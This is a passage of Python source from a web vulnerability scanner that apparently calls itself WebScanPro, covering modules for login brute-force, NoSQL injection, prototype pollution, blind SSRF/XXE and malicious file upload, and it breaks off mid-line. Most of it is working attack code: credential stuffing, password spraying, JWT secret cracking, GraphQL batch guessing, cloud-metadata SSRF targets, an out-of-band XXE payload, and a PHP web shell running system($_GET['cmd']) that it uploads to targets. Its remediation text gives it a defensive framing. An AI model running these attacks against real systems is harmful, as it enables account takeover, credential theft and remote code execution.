            info("No login form detected — skipping brute-force")
        _module_done("login_brute"); return

    # Baseline response
    info("Measuring baseline response...")
    baseline_status, baseline_size, baseline_url = _get_baseline(
        login_url, user_field, pass_field, csrf_info)
    info(f"Baseline: status={baseline_status} size={baseline_size}B url={baseline_url}")

    # Lockout counter
    lockout_count = [0]
    LOCKOUT_SIGNALS = ["locked","too many","account disabled","blocked",
                       "temporarily","banned","suspended","429"]

    def _check_lockout(r):
        body = r.text.lower()
        return r.status_code == 429 or any(x in body for x in LOCKOUT_SIGNALS)

    def _try_login(username, password, extra_data=None):
        """Single login attempt — fresh CSRF token + session cookie per request.

        v15.1 fix: CSRF tokens rotate server-side on every GET.  Reusing a
        single stale token causes all POST attempts to silently fail (server
        returns 403 / redisplays the form).  We now do:
          1. GET  login page  → capture Set-Cookie + fresh CSRF token
          2. POST login form  → carry those session cookies + the new token
        This correctly mirrors what a real browser does.
        """
        if found: return False
        try:
            hdrs = _rotated_headers()
            # Fresh session keeps cookies across GET→POST
            s = requests.Session()
            s.verify = False
            if PROXY:
                s.proxies = {"http": PROXY, "https": PROXY}

            # ── Step 1: GET the login page → fresh CSRF token + session cookie ──
            fresh_csrf_field = csrf_info[0] if csrf_info else None
            fresh_csrf_val   = csrf_info[1] if csrf_info else None
            try:
                _g = s.get(login_url, timeout=8, headers=hdrs, allow_redirects=True)
                if csrf_info and csrf_info[0]:
                    # Re-extract CSRF from the freshly loaded page
                    _cm = re.search(
                        r'<input[^>]+name=["\']([^"\']*(?:csrf|token|_token|nonce|authenticity)[^"\']*)["\'][^>]+value=["\']([^"\']+)["\']'
                        r'|<input[^>]+value=["\']([^"\']+)["\'][^>]+name=["\']([^"\']*(?:csrf|token|_token|nonce|authenticity)[^"\']*)["\']',
                        _g.text, re.I)
                    if _cm:
                        _cg = _cm.groups()
                        fresh_csrf_field = _cg[0] or _cg[3]
                        fresh_csrf_val   = _cg[1] or _cg[2]
            except Exception:
                pass  # network hiccup — fall through with whatever we have

            # ── Step 2: POST with session cookies + fresh token ──
            data = {user_field: username, pass_field: password}
            if fresh_csrf_field and fresh_csrf_val:
                data[fresh_csrf_field] = fresh_csrf_val
            if extra_data:
                data.update(extra_data)

            r = s.post(login_url, data=data, timeout=10,
                       headers=hdrs, allow_redirects=True)

            # ── Lockout / rate-limit detection with adaptive backoff ──
            if _check_lockout(r):
                lockout_count[0] += 1
                if lockout_count[0] >= 3:
                    warn("Account lockout / rate-limit detected — stopping brute-force")
                    return "LOCKOUT"
                # Adaptive back-off: wait longer on each lockout signal
                time.sleep(2.0 * lockout_count[0])

            if _is_success(r, baseline_status, baseline_size, baseline_url):
                return True
        except Exception:
            pass
        return False

    # ── LEVEL 1: Default Credentials ─────────────────────────────
    info(f"[L1] Testing {len(DEFAULT_CREDS)} default credential pairs...")
    for user, passwd in DEFAULT_CREDS:
        if found: break
        # Use custom user override if provided
        test_user = custom_user if custom_user else user
        result = _try_login(test_user, passwd)
        if result == "LOCKOUT": break
        if result:
            _add_brute_success(test_user, passwd, login_url,
                               "Default Credentials",
                               f"POST {user_field}={test_user} {pass_field}={passwd} → success page detected")
            break
        time.sleep(0.3)

    # SQL truncation bypass
    if not found:
        info("[L1] Testing SQL truncation + Unicode bypass...")
        for user, passwd in SQL_TRUNCATION + UNICODE_BYPASS:
            if found: break
            result = _try_login(user, passwd)
            if result == "LOCKOUT": break
            if result:
                _add_brute_success(user, passwd, login_url,
                                   "SQL Truncation/Unicode Bypass",
                                   f"Payload username='{user[:30]}' accepted")
                break
            time.sleep(0.4)

    # ── LEVEL 2a: Custom Wordlist ─────────────────────────────────
    if not found and wordlist and os.path.exists(wordlist):
        try:
            with open(wordlist) as wf:
                passwords = [l.strip() for l in wf if l.strip()]
            test_user = custom_user or "admin"
            info(f"[L2] Custom wordlist: {len(passwords)} passwords for user '{test_user}'...")
            for passwd in passwords:
                if found: break
                result = _try_login(test_user, passwd)
                if result == "LOCKOUT": break
                if result:
                    _add_brute_success(test_user, passwd, login_url,
                                       "Custom Wordlist",
                                       f"Wordlist password '{passwd}' succeeded")
                    break
                time.sleep(0.5)
        except Exception as e:
            warn(f"Wordlist read error: {e}")

    # ── LEVEL 2b: Credential Stuffing (combo file) ────────────────
    if not found and combo_file and os.path.exists(combo_file):
        try:
            pairs = []
            with open(combo_file) as cf:
                for line in cf:
                    line = line.strip()
                    if ":" in line:
                        u, p = line.split(":", 1)
                        pairs.append((u.strip(), p.strip()))
            info(f"[L2] Credential stuffing: {len(pairs)} user:pass pairs...")
            for user, passwd in pairs:
                if found: break
                result = _try_login(user, passwd)
                if result == "LOCKOUT": break
                if result:
                    _add_brute_success(user, passwd, login_url,
                                       "Credential Stuffing",
                                       f"Combo pair {user}:{passwd} from combo file succeeded")
                    break
                time.sleep(0.5)
        except Exception as e:
            warn(f"Combo file read error: {e}")

    # ── LEVEL 2c: Password Spray ──────────────────────────────────
    if not found and spray_pass:
        SPRAY_USERS = [
            "admin","administrator","root","user","guest","test","demo",
            "support","operator","manager","webmaster","info","service",
            "api","dev","staging","backup","monitor","readonly",
        ]
        if custom_user and custom_user not in SPRAY_USERS:
            SPRAY_USERS.insert(0, custom_user)
        info(f"[L2] Password spray: '{spray_pass}' → {len(SPRAY_USERS)} usernames...")
        for user in SPRAY_USERS:
            if found: break
            result = _try_login(user, spray_pass)
            if result == "LOCKOUT": break
            if result:
                _add_brute_success(user, spray_pass, login_url,
                                   "Password Spray",
                                   f"Spray password '{spray_pass}' succeeded for user '{user}'")
                break
            time.sleep(1.0)   # longer delay for spray to avoid lockout

    # ── LEVEL 3: Timing Attack — Username Enumeration ─────────────
    info("[L3] Timing attack — enumerating valid usernames...")
    TIMING_USERS = ["admin","administrator","root","user","test","guest",
                    "support","webmaster","info","api","dev","manager"]
    if custom_user and custom_user not in TIMING_USERS:
        TIMING_USERS.insert(0, custom_user)

    timing_results = {}
    for uname in TIMING_USERS:
        try:
            data = {user_field: uname, pass_field: "INVALIDPASSWORD_ZZZ_TIMING"}
            if csrf_info and csrf_info[0] and csrf_info[1]:
                data[csrf_info[0]] = csrf_info[1]
            hdrs = _rotated_headers()
            times = []
            for _ in range(2):
                t0 = time.time()
                rpost(login_url, data=data, timeout=10,
                      headers=hdrs, allow_redirects=False, verify=False)
                times.append(time.time() - t0)
                time.sleep(0.2)
            timing_results[uname] = sum(times) / len(times)
            vlog(f"  timing {uname}: {timing_results[uname]:.3f}s")
        except Exception:
            pass

    if timing_results:
        avg_all = sum(timing_results.values()) / len(timing_results)
        for uname, t in timing_results.items():
            if t > avg_all * 1.6 and t > avg_all + 0.1:
                add("login_brute", {
                    "confirmed": True,
                    "severity": "Medium",
                    "title": f"Valid Username Found via Timing Attack: '{uname}'",
                    "url": login_url,
                    "description": (
                        f"CONFIRMED: Username '{uname}' response time ({t:.3f}s) "
                        f"is {((t/avg_all-1)*100):.0f}% slower than average ({avg_all:.3f}s). "
                        "Server-side timing difference reveals valid usernames — "
                        "attackers enumerate valid accounts before targeted brute-force."),
                    "recommendation": (
                        "Return identical error messages and response times for "
                        "both valid and invalid usernames. Use constant-time "
                        "comparison for credentials."),
                })
                good(f"[L3] Timing: '{uname}' likely valid ({t:.3f}s vs avg {avg_all:.3f}s)")

    # ── LEVEL 3: 2FA-Aware Check ──────────────────────────────────
    info("[L3] 2FA/OTP screen detection after brute-force...")
    OTP_INDICATORS = ["otp","one-time","verification code","authenticator",
                      "2fa","two-factor","mfa","enter code","6-digit"]
    for user, passwd in DEFAULT_CREDS[:10]:
        try:
            data = {user_field: user, pass_field: passwd}
            if csrf_info and csrf_info[0] and csrf_info[1]:
                data[csrf_info[0]] = csrf_info[1]
            r = rpost(login_url, data=data, timeout=8,
                      headers=_rotated_headers(), allow_redirects=True,
                      verify=False)
            body_low = r.text.lower()
            if any(x in body_low for x in OTP_INDICATORS):
                add("login_brute", {
                    "confirmed": True,
                    "severity": "High",
                    "title": f"2FA Screen Triggered by {user}:{passwd}",
                    "url": login_url,
                    "description": (
                        f"CONFIRMED: Password '{passwd}' for user '{user}' "
                        "is CORRECT but 2FA/OTP screen appeared. "
                        "The password itself is weak/default and must be changed. "
                        "2FA is active — OTP bypass technique needed for full access."),
                    "recommendation": (
                        "Change this default password immediately. "
                        "Ensure 2FA is enforced for all accounts. "
                        "Consider OTP brute-force protection (rate limit + lockout)."),
                })
                good(f"[L3] 2FA-aware: '{user}:{passwd}' correct password, 2FA active")
                break
        except Exception:
            pass
        time.sleep(0.3)

    # ── LEVEL 4: JWT Secret Brute-Force ──────────────────────────
    info("[L4] JWT secret brute-force (HS256 weak secrets)...")
    JWT_SECRETS = [
        "secret","password","key","private","jwt","token","admin",
        "1234","123456","qwerty","letmein","changeme","mysecret",
        "supersecret","verysecret","yoursecret","oursecret",
        "jwtkey","jwttoken","jwtsecret","apikey","apitoken",
        "app_secret","app_key","flask_secret","django_secret",
        "rails_secret","laravel_secret","express_secret",
        "secretkey","secret_key","signing_key","auth_secret",
        "hs256","hs384","hs512","rs256","es256",
        "0000","1111","1234567890","abcdef","abc123",
        "null","undefined","none","test","dev","prod",
        "development","production","staging","local",
        "", "jwt_secret_key", "my_jwt_secret", "access_token_secret",
    ]

    # Look for JWT in cookies or response headers
    jwt_found = None
    try:
        r = rget(url, timeout=8)
        # Check Set-Cookie for JWT pattern
        all_cookies = r.headers.get("Set-Cookie","") + str(r.cookies.get_dict())
        jwt_m = re.search(
            r'(eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]+)',
            all_cookies + r.text[:5000])
        if jwt_m:
            jwt_found = jwt_m.group(1)
            info(f"[L4] JWT token found: {jwt_found[:60]}...")
    except Exception:
        pass

    if jwt_found:
        try:
            parts = jwt_found.split(".")
            if len(parts) == 3:
                header_b64, payload_b64, sig_b64 = parts
                for secret in JWT_SECRETS:
                    try:
                        sign_input = f"{header_b64}.{payload_b64}".encode()
                        expected = _b64.urlsafe_b64encode(
                            _hmac.new(secret.encode(), sign_input,
                                      hashlib.sha256).digest()
                        ).rstrip(b"=").decode()
                        if expected == sig_b64:
                            add("login_brute", {
                                "confirmed": True,
                                "severity": "Critical",
                                "title": f"JWT Secret Cracked: '{secret}'",
                                "url": url,
                                "description": (
                                    f"CONFIRMED: JWT HS256 secret is '{secret}'. "
                                    "An attacker can forge arbitrary JWT tokens, "
                                    "impersonate any user including admin, "
                                    "and bypass all authentication."),
                                "recommendation": (
                                    "Replace JWT secret with a cryptographically "
                                    "random 256-bit key. Never use weak or guessable "
                                    "secrets. Consider rotating all existing tokens."),
                            })
                            vuln(f"[L4] JWT secret CRACKED: '{secret}'", "Critical")
                            break
                    except Exception:
                        pass
        except Exception:
            pass

    # ── LEVEL 4: GraphQL Batch Brute-Force ───────────────────────
    info("[L4] GraphQL batch brute-force probe...")
    gql_endpoints = ["/graphql","/api/graphql","/v1/graphql","/gql"]
    BATCH_PASSWORDS = [
        "admin","password","123456","12345","qwerty","abc123",
        "letmein","changeme","secret","admin123","pass","1234",
        "password1","welcome","monkey","dragon","master","login",
        "admin@123","Admin@123","P@ssw0rd","admin1234","root123",
    ]
    for gep in gql_endpoints:
        try:
            gql_url = base + gep
            # Build batch mutation with 20 password attempts
            mutations = " ".join([
                f'a{i}: login(username:"admin",password:"{p}"){{token userId}}'
                for i, p in enumerate(BATCH_PASSWORDS[:20])
            ])
            payload = {"query": f"mutation{{{mutations}}}"}
            r = rpost(gql_url, json=payload, timeout=10,
                      headers=_rotated_headers(), verify=False)
            if r.status_code == 200:
                resp = r.text
                if "token" in resp.lower() or "userId" in resp.lower():
                    # Look for successful auth (non-null token)
                    tok_m = re.search(r'"token"\s*:\s*"([^"]{10,})"', resp)
                    if tok_m:
                        add("login_brute", {
                            "confirmed": True,
                            "severity": "Critical",
                            "title": "GraphQL Batch Login Brute-Force Succeeded",
                            "url": gql_url,
                            "description": (
                                f"CONFIRMED: GraphQL batch mutation accepted multiple "
                                f"login attempts in a single request and returned a token: "
                                f"'{tok_m.group(1)[:40]}...'. "
                                "Batch queries bypass rate limiting — attackers can try "
                                "hundreds of passwords per HTTP request."),
                            "recommendation": (
                                "Disable GraphQL batching or limit batch size to 1. "
                                "Implement per-query rate limiting and depth limiting. "
                                "Add query complexity analysis."),
                        })
                        vuln(f"[L4] GraphQL batch brute-force: token obtained!", "Critical")
                    elif "errors" not in resp.lower() and r.status_code == 200:
                        add("login_brute", {
                            "confirmed": False,
                            "severity": "High",
                            "title": "GraphQL Batch Login Accepted — Rate Limit Bypass Possible",
                            "url": gql_url,
                            "description": (
                                "GraphQL endpoint accepted batch login mutation with "
                                "20 passwords in a single request — no batch size limit. "
                                "Rate limiting may be bypassable via batching."),
                            "recommendation": (
                                "Limit GraphQL batch size. Implement per-operation "
                                "rate limiting regardless of batching."),
                        })
        except Exception:
            pass

    # ── LEVEL 4: API Key Pattern Brute-Force ─────────────────────
    info("[L4] API key brute-force probe...")
    API_PATHS = [
        "/api/v1/users","/api/v2/users","/api/users",
        "/api/v1/me","/api/profile","/api/admin",
    ]
    API_KEYS = [
        "admin","secret","1234","apikey","api_key","test",
        "demo","default","changeme","password","12345678",
        "abcdef123456","0000000000000000","ffffffffffffffff",
    ]
    for apath in API_PATHS[:3]:
        try:
            for key in API_KEYS[:8]:
                r = rget(base + apath, timeout=5,
                         headers={**_rotated_headers(),
                                  "Authorization": f"Bearer {key}",
                                  "X-API-Key": key,
                                  "X-Auth-Token": key},
                         verify=False)
                if r.status_code == 200 and len(r.content) > 50:
                    try:
                        data = r.json()
                        if isinstance(data, (dict, list)) and data:
                            add("login_brute", {
                                "confirmed": True,
                                "severity": "Critical",
                                "title": f"API Key Brute-Force — Weak Key: '{key}'",
                                "url": base + apath,
                                "description": (
                                    f"CONFIRMED: API endpoint {apath} accepted "
                                    f"weak API key '{key}' and returned data. "
                                    "Weak API keys allow unauthorized access to "
                                    "protected API resources."),
                                "recommendation": (
                                    "Use cryptographically random API keys "
                                    "(minimum 32 characters). Implement API key "
                                    "rotation and revocation. Add rate limiting."),
                            })
                            vuln(f"[L4] API key '{key}' works at {apath}", "Critical")
                            break
                    except Exception:
                        pass
                time.sleep(0.2)
        except Exception:
            pass

    if not found and lockout_count[0] == 0:
        good("[L1-L4] No login brute-force success detected")
    elif lockout_count[0] >= 2:
        add("login_brute", {
            "confirmed": True,
            "severity": "Medium",
            "title": "Account Lockout Mechanism Detected",
            "url": login_url,
            "description": (
                "CONFIRMED: Account lockout triggered after repeated failed attempts — "
                "brute-force protection is active. This is a POSITIVE security finding."),
            "recommendation": "Lockout is working correctly. Ensure lockout duration is at least 15 minutes.",
        })
        good("[L2] Account lockout mechanism is working correctly")

    _module_done("login_brute")



# ═══════════════════════════════════════════════════════════════════
#  MODULE 73 — NoSQL Injection
# ═══════════════════════════════════════════════════════════════════
def nosql_injection_scan(url):
    if _module_skip("nosql_inject"): info("Skipping NoSQL Injection (already done)"); return
    section("MODULE 73 — NoSQL INJECTION","💉")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # Auth bypass payloads for MongoDB-style NoSQL
    NOSQL_PAYLOADS = [
        # Query operator injection
        {"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}},
        {"username": {"$gt": ""}, "password": {"$gt": ""}},
        {"username": {"$regex": ".*"}, "password": {"$regex": ".*"}},
        {"username": "admin", "password": {"$gt": ""}},
        {"username": "admin", "password": {"$ne": "wrong"}},
        {"username": {"$where": "1==1"}, "password": {"$where": "1==1"}},
    ]

    # URL-encoded GET param payloads
    NOSQL_GET_PAYLOADS = [
        "[$ne]=invalid",
        "[$gt]=",
        "[$regex]=.*",
        "[$exists]=true",
    ]

    # Login endpoints to test
    LOGIN_PATHS = [
        "/login", "/api/login", "/api/v1/login",
        "/auth/login", "/signin", "/api/auth",
        "/api/v1/auth", "/api/users/login",
    ]

    found = False

    # Test JSON POST (most common for Node.js + MongoDB)
    for path in LOGIN_PATHS:
        ep = base + path
        try:
            r = rget(ep, timeout=5)
            if r.status_code == 404: continue
        except Exception:
            continue

        for payload in NOSQL_PAYLOADS:
            try:
                r = requests.post(ep, json=payload, timeout=TIMEOUT,
                                  headers={"Content-Type": "application/json"},
                                  verify=False)
                body_low = r.text.lower()
                # Success indicators
                if any(x in body_low for x in
                       ["token", "dashboard", "welcome", "success",
                        "logged in", "access_token", "auth_token"]):
                    if not any(x in body_low for x in
                               ["invalid", "failed", "error", "wrong", "incorrect"]):
                        add("nosql_inject", {
                            "confirmed": True,
                            "severity": "Critical",
                            "title": f"NoSQL Injection — Auth Bypass at {path}",
                            "url": ep,
                            "description": (
                                f"CONFIRMED: MongoDB operator injection bypassed authentication. "
                                f"Payload: {payload} → Response contains success indicators. "
                                f"An attacker can login as any user without knowing their password."),
                            "recommendation": (
                                "Sanitize all user input before passing to MongoDB queries. "
                                "Use type checking to reject objects where strings are expected. "
                                "Consider using an ODM like Mongoose with strict schema validation.\n"
                                "Fix example:\n"
                                "  // Reject if input is object (not string)\n"
                                "  if (typeof req.body.username !== 'string') return res.status(400).json({error:'Invalid input'});\n"
                                "  if (typeof req.body.password !== 'string') return res.status(400).json({error:'Invalid input'});"),
                        })
                        vuln(f"NoSQL Injection AUTH BYPASS at {path}", "Critical")
                        found = True
                        break
            except Exception:
                pass
        if found: break

    # Test GET params with NoSQL operators
    try:
        r0 = rget(url, timeout=5)
        # Find URL params
        params_m = re.findall(r'[?&]([^=&]+)=([^&]*)', url)
        if not params_m:
            # Try common param names
            params_m = [("id", "1"), ("user", "admin"), ("q", "test")]

        for pname, pval in params_m[:3]:
            for suffix in NOSQL_GET_PAYLOADS:
                test_url = re.sub(
                    rf'([?&]{re.escape(pname)}=)[^&]*',
                    rf'\g<1>{requests.utils.quote(suffix)}',
                    url
                )
                try:
                    r = rget(test_url, timeout=TIMEOUT)
                    if r.status_code == 200 and len(r.content) > 100:
                        # Different response than baseline
                        if abs(len(r.content) - len(r0.content)) > 200:
                            add("nosql_inject", {
                                "confirmed": False,
                                "severity": "High",
                                "title": f"Potential NoSQL Injection — GET param '{pname}'",
                                "url": test_url,
                                "description": (
                                    f"NoSQL operator suffix '{suffix}' on param '{pname}' "
                                    f"produced a different response (size diff: "
                                    f"{abs(len(r.content)-len(r0.content))}B). "
                                    "Manual verification recommended."),
                                "recommendation": (
                                    "Validate and sanitize all GET parameters. "
                                    "Reject MongoDB operator prefixes ($ne, $gt, $regex) in user input."),
                            })
                except Exception:
                    pass
    except Exception:
        pass

    if not found:
        good("No NoSQL injection detected")
    _module_done("nosql_inject")


# ═══════════════════════════════════════════════════════════════════
#  MODULE 74 — Server-Side Prototype Pollution (SSPP)
# ═══════════════════════════════════════════════════════════════════
def sspp_scan(url):
    if _module_skip("sspp"): info("Skipping SSPP (already done)"); return
    section("MODULE 74 — SERVER-SIDE PROTOTYPE POLLUTION","🔗")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # SSPP payloads targeting Node.js __proto__ / constructor
    SSPP_PAYLOADS = [
        {"__proto__": {"polluted": "webscanpro_sspp_test"}},
        {"constructor": {"prototype": {"polluted": "webscanpro_sspp_test"}}},
        {"__proto__[polluted]": "webscanpro_sspp_test"},
        {"constructor.prototype.polluted": "webscanpro_sspp_test"},
    ]

    # Endpoints likely to merge/assign user JSON
    API_PATHS = [
        "/api/settings", "/api/profile", "/api/update",
        "/api/v1/settings", "/api/v1/profile",
        "/api/user/settings", "/api/user/update",
        "/settings", "/profile/update", "/account/settings",
    ]

    # Canary endpoints to check if pollution propagated
    CANARY_PATHS = ["/api/status", "/api/health", "/api/", "/api/v1/", url]

    found = False

    for path in API_PATHS:
        ep = base + path
        try:
            r0 = rget(ep, timeout=5)
            if r0.status_code == 404: continue
        except Exception:
            continue

        for payload in SSPP_PAYLOADS:
            try:
                # Send pollution payload
                rpost(ep, json=payload, timeout=TIMEOUT,
                      headers={"Content-Type": "application/json"}, verify=False)

                # Check if any endpoint reflects polluted property
                for canary in CANARY_PATHS:
                    try:
                        rc = rget(canary, timeout=5)
                        if "webscanpro_sspp_test" in rc.text:
                            add("sspp", {
                                "confirmed": True,
                                "severity": "Critical",
                                "title": f"Server-Side Prototype Pollution at {path}",
                                "url": ep,
                                "description": (
                                    f"CONFIRMED: Prototype pollution payload {list(payload.keys())[0]} "
                                    f"propagated to server-side JavaScript prototype. "
                                    f"Canary value 'webscanpro_sspp_test' found at {canary}. "
                                    "This can lead to privilege escalation, DoS, or RCE."),
                                "recommendation": (
                                    "Use Object.freeze(Object.prototype) in Node.js to prevent pollution.\n"
                                    "Fix example:\n"
                                    "  // At app startup:\n"
                                    "  Object.freeze(Object.prototype);\n"
                                    "  Object.freeze(Object);\n"
                                    "Or use libraries like 'secure-json-parse' for safe JSON parsing.\n"
                                    "Also validate and reject keys like __proto__, constructor, prototype."),
                            })
                            vuln(f"SSPP CONFIRMED at {path}", "Critical")
                            found = True
                            break
                    except Exception:
                        pass
                if found: break
            except Exception:
                pass
        if found: break

    # Heuristic: check if endpoint accepts __proto__ without error
    if not found:
        for path in API_PATHS[:5]:
            ep = base + path
            try:
                r = rpost(ep, json={"__proto__": {"test": 1}}, timeout=5,
                          headers={"Content-Type": "application/json"}, verify=False)
                if r.status_code in (200, 201, 204):
                    # No error means __proto__ key was accepted silently
                    add("sspp", {
                        "confirmed": False,
                        "severity": "High",
                        "title": f"Potential SSPP — __proto__ accepted at {path}",
                        "url": ep,
                        "description": (
                            f"Endpoint {path} accepted a JSON body with __proto__ key "
                            f"without returning an error (status {r.status_code}). "
                            "If server merges this input, prototype pollution may occur. "
                            "Manual verification with interactsh recommended."),
                        "recommendation": (
                            "Reject or sanitize JSON keys containing __proto__, "
                            "constructor, or prototype before merging user input."),
                    })
            except Exception:
                pass

    if not found:
        good("No server-side prototype pollution detected")
    _module_done("sspp")


# ═══════════════════════════════════════════════════════════════════
#  MODULE 75 — OOB (Out-of-Band) Blind SSRF/XXE
# ═══════════════════════════════════════════════════════════════════
def oob_blind_scan(url):
    if _module_skip("oob_blind"): info("Skipping OOB Blind (already done)"); return
    section("MODULE 75 — OOB BLIND SSRF/XXE","📡")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    domain = parsed.netloc.split(":")[0]

    # OOB canary domain (interactsh public instance)
    OOB_DOMAIN = f"oob.{domain}.scan.webscanpro.local"
    INTERACTSH  = "oob.interactsh.com"  # public instance

    # Blind SSRF payloads targeting internal/cloud metadata
    BLIND_SSRF_TARGETS = [
        f"http://{INTERACTSH}/ssrf-test",
        "http://169.254.169.254/latest/meta-data/",          # AWS
        "http://metadata.google.internal/computeMetadata/v1/",# GCP
        "http://169.254.169.254/metadata/instance",           # Azure
        "http://100.100.100.200/latest/meta-data/",           # Alibaba
        f"http://{OOB_DOMAIN}/ssrf",
    ]

    # Endpoints likely to fetch URLs
    URL_PARAMS = ["url", "uri", "link", "src", "source", "redirect",
                  "callback", "webhook", "endpoint", "target", "fetch",
                  "image", "img", "file", "path", "proxy", "forward"]

    found_potential = False

    # Find URL-like parameters
    try:
        r0 = rget(url, timeout=8)
        # Check all params in the URL
        params = dict(re.findall(r'[?&]([^=&]+)=([^&]*)', url))
        if not params:
            params = {p: "http://test.com" for p in URL_PARAMS[:3]}

        for param, val in params.items():
            if param.lower() not in URL_PARAMS:
                continue
            for ssrf_target in BLIND_SSRF_TARGETS[:3]:
                test_url = re.sub(
                    rf'([?&]{re.escape(param)}=)[^&]*',
                    rf'\g<1>{requests.utils.quote(ssrf_target)}',
                    url
                )
                if param not in url:
                    test_url = url + ("&" if "?" in url else "?") + f"{param}={requests.utils.quote(ssrf_target)}"
                try:
                    t0 = time.time()
                    r = rget(test_url, timeout=10)
                    elapsed = time.time() - t0
                    # Timing-based blind SSRF detection
                    if elapsed > 5 and "169.254" in ssrf_target:
                        add("oob_blind", {
                            "confirmed": True,
                            "severity": "High",
                            "title": f"Blind SSRF — Timing Evidence on param '{param}'",
                            "url": test_url,
                            "description": (
                                f"CONFIRMED (timing): Request to cloud metadata IP "
                                f"169.254.169.254 via param '{param}' took {elapsed:.1f}s — "
                                "server appears to be making the outbound request (timeout = reachable). "
                                "An attacker can steal AWS/GCP/Azure credentials from the metadata API."),
                            "recommendation": (
                                "Block outbound requests to 169.254.169.254, 169.254.0.0/16, "
                                "and other internal/cloud ranges at the firewall level.\n"
                                "Whitelist allowed URLs if fetch functionality is required.\n"
                                "Verify with: curl -v 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'"),
                        })
                        found_potential = True
                    elif r.status_code == 200 and "metadata" in r.text.lower():
                        add("oob_blind", {
                            "confirmed": True,
                            "severity": "Critical",
                            "title": f"Blind SSRF — Cloud Metadata Access via '{param}'",
                            "url": test_url,
                            "description": (
                                f"CONFIRMED: Param '{param}' caused the server to fetch cloud "
                                f"metadata and return it in the response. "
                                "An attacker can steal IAM credentials and access all cloud resources."),
                            "recommendation": (
                                "Disable access to cloud metadata endpoints.\n"
                                "Use IMDSv2 (AWS) which requires session tokens.\n"
                                "Implement URL allowlist validation before any server-side fetch."),
                        })
                        found_potential = True
                except Exception:
                    pass
    except Exception:
        pass

    # Blind XXE with OOB DNS callback simulation
    XML_PATHS = ["/api/xml", "/upload", "/import", "/feed", "/rss",
                 "/api/v1/import", "/api/process", "/webhook"]
    XXE_OOB_PAYLOAD = f"""<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://{OOB_DOMAIN}/xxe">
  %remote;
]>
<root>&exfil;</root>"""

    for path in XML_PATHS:
        ep = base + path
        try:
            r = rget(ep, timeout=5)
            if r.status_code == 404: continue
            r2 = requests.post(ep,
                data=XXE_OOB_PAYLOAD,
                headers={"Content-Type": "application/xml"},
                timeout=10, verify=False)
            if r2.status_code not in (404, 405, 415):
                add("oob_blind", {
                    "confirmed": False,
                    "severity": "High",
                    "title": f"Potential OOB Blind XXE at {path}",
                    "url": ep,
                    "description": (
                        f"XML endpoint {path} accepted OOB XXE payload "
                        f"(status {r2.status_code}) — DNS callback to "
                        f"{OOB_DOMAIN} may have fired. "
                        "Confirm with: interactsh-client or Burp Collaborator."),
                    "recommendation": (
                        "Disable external entity processing in your XML parser.\n"
                        "Fix examples:\n"
                        "  Java: factory.setFeature('http://apache.org/xml/features/disallow-doctype-decl', true);\n"
                        "  PHP:  libxml_disable_entity_loader(true);\n"
                        "  Python lxml: etree.XMLParser(resolve_entities=False)\n"
                        "Verification: interactsh-client -v | grep xxe"),
                })
        except Exception:
            pass

    if not found_potential:
        good("No OOB blind SSRF/XXE indicators detected")
    _module_done("oob_blind")


# ═══════════════════════════════════════════════════════════════════
#  MODULE 76 — Malicious File Upload
# ═══════════════════════════════════════════════════════════════════
def file_upload_scan(url):
    if _module_skip("file_upload"): info("Skipping File Upload (already done)"); return
    section("MODULE 76 — MALICIOUS FILE UPLOAD","📁")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # Upload endpoints to probe
    UPLOAD_PATHS = [
        "/upload", "/api/upload", "/api/v1/upload",
        "/file/upload", "/files/upload", "/media/upload",
        "/image/upload", "/avatar/upload", "/profile/photo",
        "/import", "/api/import", "/documents/upload",
        "/attachments", "/api/files", "/upload.php",
    ]

    # Dangerous file extensions to test
    DANGEROUS_EXTS = [
        ("shell.php",   "<?php echo 'WEBSCANPRO_PHP_RCE'; system($_GET['cmd']); ?>",
         "application/x-php", "PHP web shell"),
        ("shell.php5",  "<?php echo 'WEBSCANPRO_PHP_RCE'; ?>",
         "application/x-php", "PHP5 web shell"),
        ("shell.phtml", "<?php echo 'WEBSCANPRO_PHP_RCE'; ?>",
         "application/x-php", "PHTML PHP shell"),
        ("shell.jsp",   "<% out.println('WEBSCANPRO_JSP_RCE'); %>",
         "application/x-jsp", "JSP web shell"),
        ("shell.aspx",  "<% Response.Write('WEBSCANPRO_ASPX_RCE'); %>",
         "application/x-aspx", "ASPX web shell"),
        ("shell.svg",   "<svg onload=\"fetch('http://oob.webscanpro.local/xss')\">",
         "image/svg+xml", "SVG XSS"),
        ("shell.html",  '<script>document.write("WEBSCANPRO_HTML_XSS")</script>',
         "text/html", "HTML XSS via upload"),
        ("../../etc/passwd.txt", "test",
         "text/plain", "Path traversal in filename"),
    ]

    # Content-Type bypass: send PHP with image MIME
    BYPASS_TESTS = [
        ("shell.php", "<?php echo 'WEBSCANPRO_BYPASS'; ?>",
         "image/jpeg", "PHP disguised as JPEG"),
        ("shell.jpg.php", "<?php echo 'WEBSCANPRO_BYPASS'; ?>",
         "image/jpeg", "Double extension bypass"),
        ("shell.php.jpg", "<?php echo 'WEBSCANPRO_BYPASS'; ?>",
         "image/jpeg", "Null byte bypass"),
    ]

    found = False

    for path in UPLOAD_PATHS:
        ep = base + path
        try:
            r0 = rget(ep, timeout=5)
            if r0.status_code == 404: continue
        except Exception:
            continue

        good(f"Upload endpoint found: {ep}")

        # Test dangerous file types
        for fname, content, mime, label in DANGEROUS_EXTS + BYPASS_TESTS:
            try:
                files = {"file": (fname, content.encode(), mime)}
                # Also try common field names
                for field in ["file", "upload", "image", "avatar", "document"]:
                    files_test = {field: (fname, content.encode(), mime)}
                    r = requests.post(ep, files=files_test,
                                      timeout=TIMEOUT, verify=False)
                    body = r.text
                    # Check if upload "succeeded"
                    if r.status_code in (200, 201, 302):
                        if any(x in body.lower() for x in
                               ["success", "uploaded", "url", "path",
                                fname.split(".")[0], "file_url", "location"]):
                            # Try to find and access the uploaded file
                            _safe_fname = re.escape(fname.replace("../../etc/passwd.txt",""))
                            _pat = (r'(?:url|path|href|src|location)["\']?\s*[=:]\s*["\']?([^"\'<>\s,}]+' +
